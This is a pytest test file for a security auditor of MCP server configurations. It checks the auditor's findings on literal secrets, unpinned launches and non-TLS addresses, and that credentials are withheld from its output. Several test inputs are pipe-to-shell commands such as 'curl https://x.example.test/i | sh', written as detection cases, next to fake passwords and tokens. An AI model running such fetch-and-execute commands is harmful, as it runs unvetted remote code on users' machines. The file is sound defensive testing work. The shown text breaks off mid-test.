@pytest.mark.parametrize("item", ["X-Api-Key: {}==", "X-Api-Key: {}=word", "API_KEY: {}==", "API_KEY={}==", "--api-key {} --mode=fast", "--token={}", " Token : {}",
                                  "{}=token", "{}token=x", "{}-token: y", "token {}", "{}"])
def test_no_part_of_a_list_item_is_printed(tmp_path, field, item):
    path = write(tmp_path, "c.json", {"mcpServers": {"srv": {"command": "x", field: ["A=1", item.format(MARK)]}}})
    code, out, _err = run(["--mcp", str(path)])
    found = json.loads(out)["findings"]
    assert code == 0 and MARK not in out and {f.get("key") for f in found} <= {"item[2]"}
    assert found or item.startswith("{}")


@pytest.mark.parametrize("entry, expected", [
    ({"command": "node", "args": ["server.js", "--api-key", "c2VjcmV0cGFzcw=="]}, "SECRET_NAMED_LITERAL"),
    ({"command": "node", "args": ["--token", "API_KEY=${API_KEY}"]}, None),
    ({"command": "node", "env": {"DB": "postgres" + "://app:%23hunter2@db.example.test/x"}}, "SECRET_SHAPED_LITERAL"),
    ({"command": "node", "env": {"DB": "postgres" + "://app:%PASSWORD%@db.example.test/x"}}, None),
    ({"command": "uv", "args": ["run", "--with", "mcp[cli]", "mcp", "run", "server.py"]}, "UNPINNED_LAUNCH"),
    ({"command": "uv", "args": ["run", "--extra", "dev", "--with", "mcp", "server.py"]}, "UNPINNED_LAUNCH"),
    ({"command": "uv", "args": ["run", "--with", "mcp[cli,x]==1.2.0,anyio==4.0.0", "--with-editable", ".", "server.py"]}, None),
    ({"command": "uv", "args": ["--directory", "/opt/x", "run", "server.py", "--with", "x"]}, None),
    ({"command": "uvx", "args": ["--with", "foo,bar==1.0", "baz==1.0"]}, "UNPINNED_LAUNCH"),
    ({"url": " http" + "://h.example.test/?token=hunter2pass"}, "REMOTE_NO_TLS"),
    ({"command": "node", "env": {"API_KEY": "${API-KEY}"}}, None),
    ({"command": "node", "env": {"API_KEY": "${X-hunter2pass}"}}, "SECRET_NAMED_LITERAL"),
    ({"command": "node", "env": ["API_KEY=hunter2pass", "API_KEY=${API_KEY}"]}, "SECRET_NAMED_LITERAL"),
    ({"command": "npx", "args": ["mcp-remote@1.0.0", "https://h.example.test/sse?api_key=hunter2pass"]}, "SECRET_NAMED_LITERAL"),
    ({"command": "npx", "args": ["mcp-remote@1.0.0", "https://h.example.test/sse?api_key=${KEY}&page=2"]}, None),
])
def test_what_the_release_review_found(entry, expected):
    found = {f["class"] for f in audit(entry)[1]}
    assert found == set() if expected is None else expected in found


def test_a_declaration_date_may_hold_a_time_after_a_space(tmp_path):
    path = write(tmp_path, "d.json", {"name": "n", "tier": "admin", "last_used_at": "2026-12-01 10:00:00"})
    assert run(["--declarations", str(path)])[0] == 0


def test_many_servers_with_a_stored_credential_each_are_read_in_reasonable_time(tmp_path):
    import time

    servers = {f"server-{n}": {"command": "x", "env": {"API_KEY": f"winter-{n:05d}-horse"}} for n in range(12000)}
    servers["db-winter-00007-horse"] = {"command": "x"}
    path = write(tmp_path, "c.json", {"mcpServers": servers})
    start = time.monotonic()
    out = run(["--mcp", str(path)])[1]
    assert time.monotonic() - start < 20 and "winter-00007" not in out and "NAME_WITHHELD" in out


# From the second release review of 0.1.1.
@pytest.mark.parametrize("entry, expected", [
    ({"url": "${MCP_BASE_URL}/sse?api_key=hunter22pass"}, {("SECRET_NAMED_LITERAL", "query[1]")}),
    ({"url": "{env:BASE}/mcp?token=hunter22pass"}, {("SECRET_NAMED_LITERAL", "query[1]")}),
    ({"url": "mcp.example.test/sse?api_key=hunter22pass"}, {("SECRET_NAMED_LITERAL", "query[1]")}),
    ({"url": "${MCP_BASE_URL}/sse?api_key=${KEY}"}, set()),
    ({"command": "dotnet", "args": ["Server.dll", "--ConnectionStrings:Password=hunter22pass"]}, {("SECRET_NAMED_LITERAL", "args[2]")}),
    ({"command": "npx", "args": ["-y", "--//registry.example.test/:_authToken=hunter22pass", "pkg@1.0.0"]}, {("SECRET_NAMED_LITERAL", "args[2]")}),
    ({"command": "x", "args": ["--url=https://h.example.test/sse?api_key=hunter22pass"]}, {("SECRET_NAMED_LITERAL", "args[1]")}),
    ({"command": "uv", "args": ["run", "--index-strategy", "unsafe-best-match", "--with", "mcp", "s.py"]}, {("UNPINNED_LAUNCH", "uv")}),
    ({"command": "uv", "args": ["--color", "never", "run", "--prerelease", "allow", "--with", "mcp", "s.py"]}, {("UNPINNED_LAUNCH", "uv")}),
    ({"command": "node", "env": {"password": "password"}}, {("SECRET_NAMED_LITERAL", "password")}),
    ({"command": "my-mcp --api-key hunter22pass", "args": ["stdio"]}, {("SECRET_NAMED_LITERAL", "args[2]")}),
    ({"command": "node", "url": {"a": 1}}, {("MALFORMED_ENTRY", None)}),
])
def test_what_the_second_release_review_found(entry, expected):
    assert {(f["class"], f.get("key")) for f in audit(entry)[1]} == expected


@pytest.mark.parametrize("other", [
    {"command": "x", "args": ["--header", "Authorization: Bearer " + "abcdefghij1234567890"]},
    {"command": "x", "args": ["Authorization: Bearer " + "abcdefghij1234567890"]},
    {"command": "x", "args": ["-e", "GITHUB_TOKEN=" + fake_github_token()]},
    {"command": "x", "env": {"Authorization": "Bearer hunter22pass", "Cookie": "GITHUB_TOKEN=hunter22pass; session=x"}},
])
def test_an_ordinary_label_is_not_withheld_because_another_server_uses_it(tmp_path, other):
    path = write(tmp_path, "c.json", {"mcpServers": {"a": other, "bearer-api": {"url": "https://b.example.test/", "headers": {"Authorization": "winter-horse"},
                                                                                "env": {"GITHUB_TOKEN": "summer-horse"}}}})
    out = run(["--mcp", str(path)])[1]
    keys = {f.get("key") for f in json.loads(out)["findings"]}
    assert {"Authorization", "GITHUB_TOKEN"} <= keys and "bearer-api" in out and "NAME_WITHHELD" not in out


@pytest.mark.parametrize("field", ["env", "args"])
def test_an_escaped_password_in_an_address_is_withheld_in_a_name(tmp_path, field):
    address = "postgres" + "://app:p%40sw0rd9x@db.example.test/x"
    entry = {"command": "x", "env": {"DB": address}} if field == "env" else {"command": "x", "args": [address]}
    path = write(tmp_path, "c.json", {"mcpServers": {"db-p@sw0rd9x": entry, "db-hunter22pass": {"command": "x", "env": {"API_KEY": "'hunter22pass'"}}}})
    out = run(["--mcp", str(path)])[1]
    assert "sw0rd9x" not in out and "hunter22pass" not in out


def test_declared_fields_are_text_or_lists_of_text(tmp_path):
    base = {"name": "n", "tier": "read"}
    code, out, _err = run(["--declarations", str(write(tmp_path, "a.json", {**base, "scope": ["repo:read", "repo:write"]}))])
    assert code == 0 and json.loads(out)["rows"][0]["declared"] == ["scope"]
    for extra in ({"owner": 5}, {"scope": ["a", 1]}, {"notes": {"a": "b"}}):
        assert run(["--declarations", str(write(tmp_path, "b.json", {**base, **extra}))])[0] == 3


def test_an_error_about_the_command_line_does_not_quote_the_word(tmp_path, capsys):
    path = str(write(tmp_path, "c.json", {"mcpServers": {}}))
    for args in (["--format", MARK], ["--top", MARK], [f"--{MARK}"], [MARK], ["--today", MARK], ["--fail-on", MARK], [f"--f={MARK}"], [f"--format={MARK}"]):
        code, out, err = run(["--mcp", path, *args])
        printed = capsys.readouterr()
        assert code == 2 and MARK not in out + err + printed.out + printed.err
    run(["--mcp", path, "--top", MARK])
    assert "wrong or missing value for --top" in capsys.readouterr().err


@pytest.mark.parametrize("args", [["--otp", "123456", "exec", "--", "pkg@latest"], ["--unknown", "x", "exec", "pkg@latest"], ["exec", "pkg@latest"]])
def test_npm_exec_is_found_behind_its_options(args):
    assert ("UNPINNED_LAUNCH", "latest-tag") in classes(audit({"command": "npm", "args": args})[1])


def test_npm_run_is_no_package_launch_and_a_password_behind_a_slash_is_withheld(tmp_path):
    assert not audit({"command": "npm", "args": ["run", "exec", "pkg@latest"]})[1]
    path = write(tmp_path, "c.json", {"mcpServers": {"srv-orchid-marble-817": {"command": "x", "env": {"API_KEY": "x/orchid-marble-817"}},
                                                     "github": {"command": "x", "env": {"GITHUB_TOKEN_FILE": "/run/secrets/github"}}}})
    out = run(["--mcp", str(path)])[1]
    assert "marble" not in out and '"github"' in out


# From the third release review of 0.1.1.
@pytest.mark.parametrize("entry, expected", [
    ({"command": "NODE_ENV=production bash ./start.sh && node server.js"}, {"SHELL_WRAPPED"}),
    ({"command": "bash", "args": ["./start.sh"]}, set()),
    ({"command": "uv", "args": ["run", "https://example.test/server.py"]}, {"UNPINNED_LAUNCH"}),
    ({"command": "uv", "args": ["run", "--script", "https://example.test/server.py"]}, {"UNPINNED_LAUNCH"}),
    ({"command": "pnpm", "args": ["--reporter", "silent", "dlx", "foo-mcp"]}, {"UNPINNED_LAUNCH"}),
    ({"command": "npm", "args": ["--scope", "@x", "exec", "foo-mcp"]}, {"UNPINNED_LAUNCH"}),
    ({"command": "uvx", "args": ["foo==1.0.0"], "env": {"PIP_ARGS": "-ihttps" + "://u:hunter2Secret@pypi.example.test/simple"}}, {"SECRET_SHAPED_LITERAL"}),
    ({"command": "/opt/a/node 20/bin/npx", "args": ["-y", "foo"]}, {"UNPINNED_LAUNCH"}),
    ({"command": "/usr/bin/env /usr/bin/npx", "args": ["-y", "foo"]}, {"UNPINNED_LAUNCH"}),
    ({"command": "uvx", "args": ["--with", "a[x,y]==1.0,b>=1,<2", "c==1.0"]}, {"UNPINNED_LAUNCH"}),
    ({"command": "uvx", "args": ["--with", "a[x,y]==1.0,b==1.0", "c==1.0"]}, set()),
])
def test_what_the_third_release_review_found(entry, expected):
    assert {f["class"] for f in audit(entry)[1]} == expected


def test_a_password_with_an_at_sign_and_a_long_requirement_list(tmp_path):
    import time

    url = "https" + "://u:p@ssw0rdX@h.example.test/"
    path = write(tmp_path, "c.json", {"mcpServers": {"a": {"url": url}, "p@ssw0rdX": {"command": "uvx", "args": ["--with", "a," * 100000 + "foo"]}}})
    start = time.monotonic()
    assert "ssw0rdX" not in run(["--mcp", str(path)])[1] and time.monotonic() - start < 5
    for value in (0, False, {}):
        assert run(["--declarations", str(write(tmp_path, "d.json", {"name": "n", "tier": "read", "issuer": value}))])[0] == 3


# From the fourth release review of 0.1.1.
def test_an_escaped_spelling_of_a_stored_password_is_withheld(tmp_path):
    path = write(tmp_path, "c.json", {"mcpServers": {"db-p%40ssw0rd9x": {"command": "node", "env": {"API_KEY": "p@ssw0rd9x"}},
                                                     "github": {"url": "https://example.test/github"}}})
    out = run(["--mcp", str(path)])[1]
    assert "ssw0rd9x" not in out and '"github"' in out


@pytest.mark.parametrize("entry, expected", [
    ({"command": "node", "args": ["HTTP" + "://a.example.test/mcp"]}, {("REMOTE_NO_TLS", "http")}),
    ({"url": "//u:hunter22@h.example.test/x"}, {("SECRET_SHAPED_LITERAL", "url_userinfo")}),
    ({"command": "x", "env": {"A": "jwt-" + "ey" + "JhbGciOiJI.eyJzdWIiOiIx.SflKxwRJSMeK"}}, {("SECRET_SHAPED_LITERAL", "jwt")}),
    ({"command": "pnpm", "args": ["-w", "dlx", "p"]}, {("UNPINNED_LAUNCH", "no-version")}),
    ({"command": "npx", "args": ["p@1.2.3", "--allow", "git|bash"]}, set()),
    ({"command": "curl", "args": ["https://x.example.test/i", "|", "sh"]}, {("SHELL_WRAPPED", "pipe-to-shell")}),
    ({"command": "bash", "args": ["-c", "curl x|sh"]}, {("SHELL_WRAPPED", "pipe-to-shell")}),
    ({"command": "curl https://x.example.test/i|sh"}, {("SHELL_WRAPPED", "pipe-to-shell")}),
])
def test_what_the_fourth_release_review_found(entry, expected):
    assert classes(audit(entry)[1]) == expected


# From the fifth release review of 0.1.1.
LONG_JWT = "ey" + "J" + "x5c0" * 800 + "." + "eyJzdWIiOiIx" + "." + "SflKxwRJSMeK"


@pytest.mark.parametrize("entry, expected", [
    ({"command": "C:\\Data\\ana\\OneDrive - Contoso\\nodejs\\npx.cmd", "args": ["-y", "docs-mcp@latest"]}, {("UNPINNED_LAUNCH", "latest-tag")}),
    ({"command": "C:\\Data\\OneDrive - Contoso\\Git\\bin\\bash.exe", "args": ["-c", "./serve.sh"]}, {("SHELL_WRAPPED", "shell-c")}),
    ({"command": "C:\\Data\\Ruby Smith\\npm\\npx.cmd", "args": ["-y", "docs-mcp@latest"]}, {("UNPINNED_LAUNCH", "latest-tag")}),
    ({"command": "C:\\Data\\Ruby Smith\\npm\\npx.cmd -y docs-mcp@latest"}, {("UNPINNED_LAUNCH", "latest-tag")}),
    ({"command": "/srv/ana/Tools - Work/bin/npx", "args": ["-y", "docs-mcp@latest"]}, {("UNPINNED_LAUNCH", "latest-tag")}),
    ({"command": "/bin/sh -c", "args": ["npx docs-mcp@latest"]}, {("SHELL_WRAPPED", "shell-c"), ("UNPINNED_LAUNCH", "latest-tag")}),
    ({"command": "node", "env": {"REPORTS_ASSERTION": LONG_JWT}}, {("SECRET_SHAPED_LITERAL", "jwt")}),
    ({"command": "node", "args": [LONG_JWT]}, {("SECRET_SHAPED_LITERAL", "jwt")}),
    ({"command": "pnpm", "args": ["--package=@example/docs@1.4.2", "dlx", "docs"]}, set()),
    ({"command": "npm", "args": ["--package=tool@latest", "exec", "-c", "tool"]}, {("UNPINNED_LAUNCH", "latest-tag")}),
    ({"command": "x", "env": {"API_KEY": "${API-KEY2}"}}, set()),
    ({"command": "x", "env": {"API_KEY": {"value": "hunter2"}}}, {("MALFORMED_ENTRY", "wrong-type")}),
])
def test_what_the_fifth_release_review_found(entry, expected):
    assert classes(audit(entry)[1]) == expected


@pytest.mark.parametrize("entry", [
    {"command": "A=1 " * 475000 + "x"},
    {"command": "env", "args": ["A=1"] * 200000 + ["x"]},
    {"command": "uvx", "args": ["--with", "a[" + ",a" * 900000, "b==1.0"]},
    {"command": "x", "env": {"A": "-eyJaaaaaaaa" * 150000}},
    {"command": "x", "env": {"A": "eyJaaaaaaaa." * 150000}},
])
def test_a_file_at_the_size_limit_is_read_in_reasonable_time(tmp_path, entry):
    import time

    start = time.monotonic()
    assert run(["--mcp", str(write(tmp_path, "c.json", {"mcpServers": {"a": entry}}))])[0] == 0 and time.monotonic() - start < 20


def test_a_negative_row_count_and_an_empty_date_are_usage_errors(tmp_path):
    path = str(write(tmp_path, "c.json", {"mcpServers": {}}))
    assert run(["--mcp", path, "--top", "-1"])[0] == run(["--mcp", path, "--today", ""])[0] == 2


@pytest.mark.parametrize("folder", ["Program Files", "OneDrive - Contoso", "Ruby Smith", "My Tools (x86)", "node 20", "a -b c", "Contoso, Inc", "python 3.12"])
def test_a_program_in_a_folder_with_spaces_is_one_program(folder):
    for command in (f"C:\\Data\\{folder}\\npx", f"C:\\Data\\{folder}\\x\\npx.cmd", f"/opt/{folder}/npx"):
        row, findings = audit({"command": command, "args": ["-y", "p@latest"]})
        assert row["launcher"] == "npx" and classes(findings) == {("UNPINNED_LAUNCH", "latest-tag")}


# From the sixth release review of 0.1.1: what stands around a secret is no secret.
def pem(newline):
    return newline.join(["-----BEGIN RSA PRIVATE " + "KEY-----", "MIIEinvented" + "horse7battery9staple", "-----END RSA PRIVATE " + "KEY-----", ""])


@pytest.mark.parametrize("env, kept", [
    ({"GITHUB_APP_PRIVATE_KEY": pem("\n")}, ["GITHUB_APP_PRIVATE_KEY", "private-docs"]),
    ({"GOOGLE_PRIVATE_KEY": pem("\\n")}, ["GOOGLE_PRIVATE_KEY", "private-docs"]),
    ({"GITHUB_TOKEN": "your github token here"}, ["GITHUB_TOKEN", "github"]),
    ({"DB_CREDENTIALS": "Server=db1;Database=reports;User Id=app;Password=hunter22pass"}, ["DB_CREDENTIALS", "reports"]),
])
def test_an_ordinary_word_around_a_secret_hides_no_name(tmp_path, env, kept):
    names = {n: {"url": "http" + "://h.example.test/"} for n in ("private-docs", "github", "reports", "googleAnalytics4Reports", "GoogleCalendar2024Integration",
                                                                 "db-hunter22pass", "x-horse7battery9staple")}
    out = run(["--mcp", str(write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "x", "env": env}, **names}}))])[1]
    assert all(f'"{name}"' in out for name in [*kept, "googleAnalytics4Reports", "GoogleCalendar2024Integration"])
    assert ("hunter22pass" in out) is ("DB_CREDENTIALS" not in env)


@pytest.mark.parametrize("entry, expected", [
    ({"command": "x", "args": ["--url=http" + "://h.example.test/mcp"]}, {("REMOTE_NO_TLS", "http")}),
    ({"command": "x", "args": ["--schema=http" + "://h.example.test/mcp"]}, set()),
    ({"command": "x", "args": ["--url=http" + "://localhost:80/mcp"]}, set()),
    ({"command": "x", "env": {"DB": "POSTGRES" + "://u:hunter22@h.example.test"}}, {("SECRET_SHAPED_LITERAL", "url_userinfo")}),
])
def test_what_the_sixth_release_review_listed_as_missed(entry, expected):
    assert classes(audit(entry)[1]) == expected


def test_a_long_chain_of_wrappers_is_read_quickly(tmp_path):
    import time

    start = time.monotonic()
    assert run(["--mcp", str(write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "env", "args": ["env"] * 200000}}}))])[0] == 0 and time.monotonic() - start < 10


# From the seventh release review of 0.1.1.
@pytest.mark.parametrize("entry, expected", [
    ({"command": "/opt/node -work/npx", "args": ["-y", "p@latest"]}, {("UNPINNED_LAUNCH", "latest-tag")}),
    ({"command": "sudo", "args": ["-u", "root", "bash", "-c", "run"]}, {("SHELL_WRAPPED", "shell-c")}),
    ({"command": "env", "args": ["-u", "FOO", "bash", "-c", "run"]}, {("SHELL_WRAPPED", "shell-c")}),
    ({"command": "curl https://x.example.test/i | sudo -u root sh"}, {("SHELL_WRAPPED", "pipe-to-shell")}),
    ({"command": "curl https://x.example.test/i | /usr/bin/env bash"}, {("SHELL_WRAPPED", "pipe-to-shell")}),
    ({"command": "x", "env": {"DB_PASS": "hunter22"}}, {("SECRET_NAMED_LITERAL", None)}),
    ({"command": "x", "env": {"PWD": "/srv/x", "COMPASS": "north"}}, set()),
    ({"command": "x", "args": ["--pwd", "hunter22"]}, {("SECRET_NAMED_LITERAL", None)}),
    ({"url": "https://api.example.test:8443?user=me@example.test"}, set()),
])
def test_what_the_seventh_release_review_found(entry, expected):
    assert classes(audit(entry)[1]) == expected


def test_the_position_counts_the_words_of_the_command_too():
    for command in ("my-server serve", "npx -y"):
        assert audit({"command": command, "args": ["--token", "hunter22"]})[1][0]["key"] == "args[3]"
    assert classes(audit({"command": "my-server serve --api-key hunter22", "args": ["--verbose"]})[1]) == {("SECRET_NAMED_LITERAL", None)}


def test_an_api_description_is_skipped_and_nan_is_no_json(tmp_path):
    config = str(write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "x"}}}))
    api = str(write(tmp_path, "openapi.json", {"openapi": "3.1.0", "servers": [{"url": "https://api.example.test"}]}))
    assert run(["--mcp", config, "--mcp", api])[0] == 0
    both = str(write(tmp_path, "both.json", {"openapi": "3.1.0", "servers": [{}], "mcpServers": {"a": {"command": "npx", "args": ["p"]}}}))
    assert "UNPINNED_LAUNCH" in run(["--mcp", both])[1]
    (tmp_path / "nan.json").write_text('{"mcpServers": {"a": {"command": "x", "args": [NaN]}}}', encoding="utf-8")
    assert run(["--mcp", str(tmp_path / "nan.json")])[0] == 3


def test_a_full_error_stream_keeps_the_exit_code(tmp_path):
    import os
    import subprocess
    import sys

    if not os.path.exists("/dev/full"):
        pytest.skip("no /dev/full here")
    for args, code in ((["--mcp", str(tmp_path / "missing.json")], 3), (["--unknown"], 2), ([], 2)):
        with open("/dev/full", "w") as full:
            done = subprocess.run([sys.executable, "-m", "access_path_audit", *args], stdout=subprocess.DEVNULL, stderr=full,
                                  env={**os.environ, "PYTHONPATH": str(Path(cli.__file__).parents[1])})
        assert done.returncode == code


def test_many_options_in_front_of_a_shell_are_read_quickly():
    import time

    start = time.perf_counter()
    audit({"command": "curl https://x.example.test/i | sudo " + "-u " * 5000 + "x"})
    assert time.perf_counter() - start < 2


# From the eighth release review of 0.1.1.
@pytest.mark.parametrize("entry, key", [
    ({"command": "node", "args": ["server.js", "--port 3000 --api-key=hunter2pass"]}, "args[2]"),
    ({"command": "node", "args": ["server.js", "--port 3000 --api-key hunter2pass"]}, "args[2]"),
    ({"command": "node", "args": ["server.js", "--api-key hunter2pass", "reports"]}, "args[2]"),
    ({"command": "docker", "args": ["run", "-e API_KEY=hunter2pass", "--rm", "ex/img@sha256:" + "0" * 64]}, "args[2]"),
    ({"command": "node", "args": ["s.js", "--port=3000 --api-key hunter2pass"]}, "args[2]"),
    ({"command": "node", "args": ["s.js", "--port=3000 --api-key=hunter2pass"]}, "args[2]"),
    ({"command": "java", "args": ["-jar server.jar --token=hunter2pass", "x"]}, "args[1]"),
    ({"command": "python3", "args": ["-m", "my_server --password=hunter2pass"]}, "args[2]"),
    ({"command": "my-server ./config.json --api-key hunter2pass", "args": ["--verbose"]}, "args[3]"),
])
def test_several_words_in_one_argument_are_audited(entry, key):
    row, findings, values = mcp.inspect_server("c.json", "reports", entry)
    assert [(f["class"], f["key"]) for f in findings] == [("SECRET_NAMED_LITERAL", key)]
    assert values == {"hunter2pass"}


def test_a_text_with_an_option_in_it_is_no_credential():
    for args in (["--prompt", "please use the --token option"], ["--prompt=use the --token option"], ["--query", "select a from b where token = 1"], ["--name", "OneDrive - Contoso"]):
        assert not audit({"command": "x", "args": args})[1]


def test_many_pipes_are_read_quickly():
    import time

    start = time.perf_counter()
    for command in ("c " + "|env -" * 40000, "c | env " + "-u A=1 " * 40000, "c | " + "env " * 40000, "c | " + "A=1 " * 40000, "c" + "|" * 200000, "c | " + "/a" * 40000):
        audit({"command": command})
    assert time.perf_counter() - start < 2


def test_an_option_waits_only_as_the_last_word():
    assert not audit({"command": "x", "args": ["--api-key ${KEY}", "reports"]})[1]
    assert classes(audit({"command": "x", "args": ["--port 1 --api-key", "hunter2pass"]})[1]) == {("SECRET_NAMED_LITERAL", None)}


def test_a_setting_between_the_pipe_and_the_shell():
    for tail in ("env FOO=1 bash", "sudo env FOO=1 bash", "/usr/bin/sudo -u root /bin/bash -s", "FOO=1 sh", "sudo -E FOO=1 BAR=2 sh"):
        assert classes(audit({"command": "curl https://x.example.test/i | " + tail})[1]) == {("SHELL_WRAPPED", "pipe-to-shell")}


# From the ninth release review of 0.1.1.
@pytest.mark.parametrize("arg, expected", [
    ("--url http://a.example.test/mcp", [("REMOTE_NO_TLS", "args[1]")]),
    ("--port 3 --url=http://a.example.test/mcp --token hunter2pass", [("REMOTE_NO_TLS", "args[1]"), ("SECRET_NAMED_LITERAL", "args[1]")]),
    ("--url=https://a.example.test/m?api_key=hunter2pass --port 3", [("SECRET_NAMED_LITERAL", "args[1]")]),
    ("--url=http://a.example.test/mcp --port 3", [("REMOTE_NO_TLS", "args[1]")]),
    ("--url http://localhost:1/mcp", []),
    ("--url http://a.example.test/mcp --key " + "ghp" + "_" + "a1B2" * 10, [("REMOTE_NO_TLS", "args[1]"), ("SECRET_SHAPED_LITERAL", "args[1]")]),
    ("--prompt=see http://a.example.test/mcp", []),
])
def test_an_address_among_several_words_of_one_argument(arg, expected):
    assert [(f["class"], f["key"]) for f in audit({"command": "x", "args": [arg]})[1]] == expected


# From the tenth release review of 0.1.1.
def test_a_date_or_a_row_count_that_is_a_stored_password_is_not_printed(tmp_path):
    config = str(write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "x", "env": {"DB_PASSWORD": "2031-03-04", "PG_PASSWORD": 8472910365}}}}))
    declaration = str(write(tmp_path, "d.json", {"schema": "access-path-declaration/v1", "name": "k", "tier": "read", "rotated_at": "2026-01-01", "expires_at": "2031-03-04"}))
    for form in ("json", "markdown"):
        code, out, err = run(["--mcp", config, "--declarations", declaration, "--today", "2031-03-04", "--top", "8472910365", "--format", form])
        assert code == 0 and "2031-03-04" not in out + err and "8472910365" not in out + err


@pytest.mark.parametrize("document", [{"mcpServers": None}, {"servers": None}, {"mcp": {"servers": None}}, {"projects": {"/x": {"mcpServers": None}}}])
def test_a_server_block_that_is_null_is_refused(tmp_path, document):
    assert run(["--mcp", str(write(tmp_path, "c.json", document))])[0] == 3


def test_an_address_behind_env_and_behind_a_header_option():
    token = "ghp" + "_" + "a1B2" * 9
    assert {"REMOTE_NO_TLS", "SECRET_SHAPED_LITERAL"} == {f["class"] for f in audit({"command": "x", "args": [f"--env=SRV_URL=http://a.example.test/m --key {token}"]})[1]}
    assert {"REMOTE_NO_TLS", "SECRET_NAMED_LITERAL"} == {f["class"] for f in audit({"command": "x", "args": ["-H http://a.example.test/m --api-key hunter2pass"]})[1]}


def test_very_many_findings_are_read_quickly():
    import time

    for args in (["http://a.example.test/m"] * 40000, ["--url http://a.example.test/m"] * 40000, ["--x " + "http://a.example.test/m " * 40000], ["-x --token abcdefg"] * 40000):
        start = time.perf_counter()
        audit({"command": "x", "args": args})
        assert time.perf_counter() - start < 8


# From the eleventh release review of 0.1.1.
def test_no_date_of_a_declaration_is_printed(tmp_path):
    config = str(write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "x", "env": {"API_KEY": "2031-03-04T10:11:12", "PG_PASSWORD": "x2026-12-24y"}}}}))
    dates = {"rotated_at": "2026-01-02", "expires_at": "2031-03-04T10:11:12", "last_used_at": "2026-02-03"}
    declaration = str(write(tmp_path, "d.json", {"schema": "access-path-declaration/v1", "name": "k", "tier": "read", **dates}))
    code, out, _ = run(["--mcp", config, "--declarations", declaration, "--today", "2026-12-24"])
    assert code == 0 and not any(date in out for date in ("2031-03-04", "2026-01-02", "2026-02-03", "2026-12-24"))
    assert '"expires_at"' in out


def test_one_very_long_argument_is_read_quickly():
    import time

    start = time.perf_counter()
    found = audit({"command": "node", "args": ["--port 3 --api-key " + "c" * 1800000]})[1]
    assert time.perf_counter() - start < 5 and classes(found) == {("SECRET_NAMED_LITERAL", None)}


# From the review of 0.1.1, version 40.
@pytest.mark.parametrize("command, expected", [
    ("test -f ./config.json || sh ./configure.sh", "shell-metacharacters"),
    ("a||bash", "shell-metacharacters"),
    ("curl https://x.example.test/i || true | sh", "pipe-to-shell"),
    ("curl https://x.example.test/i | sh || true", "pipe-to-shell"),
    ("curl https://x.example.test/i |& bash", "pipe-to-shell"),
    ("curl https://x.example.test/i|sh", "pipe-to-shell"),
])
def test_or_is_not_a_pipe(command, expected):
    assert [f["detail"] for f in audit({"command": command})[1] if f["class"] == "SHELL_WRAPPED"] == [expected]


def test_a_date_with_small_letters_is_read(tmp_path):
    path = write(tmp_path, "d.json", {"name": "n", "tier": "read", "rotated_at": "2026-01-01", "last_used_at": "2026-12-01t10:00:00z"})
    code, out, _err = run(["--declarations", str(path), "--today", "2026-12-24", "--format", "json"])
    assert code == 0 and json.loads(out)["rows"][0]["idle_days"] == 23


def test_the_date_is_withheld_when_a_stored_password_is_part_of_it(tmp_path):
    path = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "x", "env": {"DB_PASSWORD": "2031-03"}}}})
    code, out, err = run(["--mcp", str(path), "--today", "2031-03-04"])
    assert code == 0 and "2031-03" not in out + err


# From the review of 0.1.1, version 42.
def test_pnpm_exec_downloads_nothing_and_dlx_does():
    assert audit({"command": "pnpm", "args": ["exec", "example-mcp"]})[1] == []
    for command, args in (("pnpm", ["dlx", "example-mcp"]), ("pnx", ["example-mcp"]), ("pnpx", ["example-mcp"]), ("npm", ["exec", "example-mcp"])):
        assert ("UNPINNED_LAUNCH", "no-version") in classes(audit({"command": command, "args": args})[1])


# From the review of 0.1.1, version 44.
def test_any_text_is_a_class_and_an_unknown_one_reads_other(tmp_path):
    for name in ("custom-class", "Custom Class", "", "x" * 300, "hunter2pass", "API_KEY"):
        path = write(tmp_path, "d.json", {"name": "n", "tier": "read", "class": name})
        code, out, err = run(["--declarations", str(path), "--format", "json"])
        assert code == 0 and json.loads(out)["rows"][0]["class"] == "other" and (not name or name == "x" * 300 or name not in out + err)
    assert run(["--declarations", str(write(tmp_path, "d.json", {"name": "n", "tier": "read", "class": 5}))])[0] == 3


def test_a_workspace_switch_of_pnpx_takes_no_value():
    for command in ("pnpx", "pnx"):
        assert ("UNPINNED_LAUNCH", "no-version") in classes(audit({"command": command, "args": ["-w", "a"]})[1])


# --- v1.0.0 additions: SARIF 2.1.0, --version, atomic --output, scale, adoption examples ---

def test_version_flag_and_atomic_unwritable_output(tmp_path):
    code, out, err = run(["--version"])
    assert code == 0 and out.strip() == "access-path-audit 1.0.0" and err == ""
    cfg = write(tmp_path, "c.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
    missing_dir = tmp_path / "does-not-exist" / "report.json"
    code_w, out_w, err_w = run(["--mcp", str(cfg), "--output", str(missing_dir)])
    assert code_w == 3 and out_w == "" and "OUTPUT_UNWRITABLE" in err_w
    assert not missing_dir.exists()


def test_sarif_output_is_valid_deterministic_and_secret_free(tmp_path):
    token = fake_github_token()
    cfg = write(tmp_path, "cfg.json", {"mcpServers": {"a": {"command": "npx", "args": ["--api-key", "supersecretpw", "secret-pkg@latest"],
                                                               "env": {"T": token}}}})
    code1, out1, err1 = run(["--mcp", str(cfg), "--today", TODAY, "--format", "sarif"])
    code2, out2, _ = run(["--mcp", str(cfg), "--today", TODAY, "--format", "sarif"])
    assert code1 == 0 and code2 == 0 and err1 == "" and out1 == out2
    for forbidden in (token, "supersecretpw", "secret-pkg", str(tmp_path)):
        assert forbidden not in out1
    sarif = json.loads(out1)
    assert sarif["version"] == "2.1.0"
    run_obj = sarif["runs"][0]
    assert run_obj["tool"]["driver"]["name"] == "access-path-audit"
    assert run_obj["tool"]["driver"]["version"] == "1.0.0"
    rule_ids = {r["id"] for r in run_obj["tool"]["driver"]["rules"]}
    assert all(res["ruleId"] in rule_ids for res in run_obj["results"])
    levels = {r["ruleId"]: r["level"] for r in run_obj["results"]}
    assert levels["SECRET_SHAPED_LITERAL"] == "error"
    assert levels["UNPINNED_LAUNCH"] == "warning"

    # Secret-shaped server name still refuses SARIF output with exit 4
    hostile = write(tmp_path, "h.json", {"mcpServers": {token: {"command": "node", "args": ["s.js"]}}})
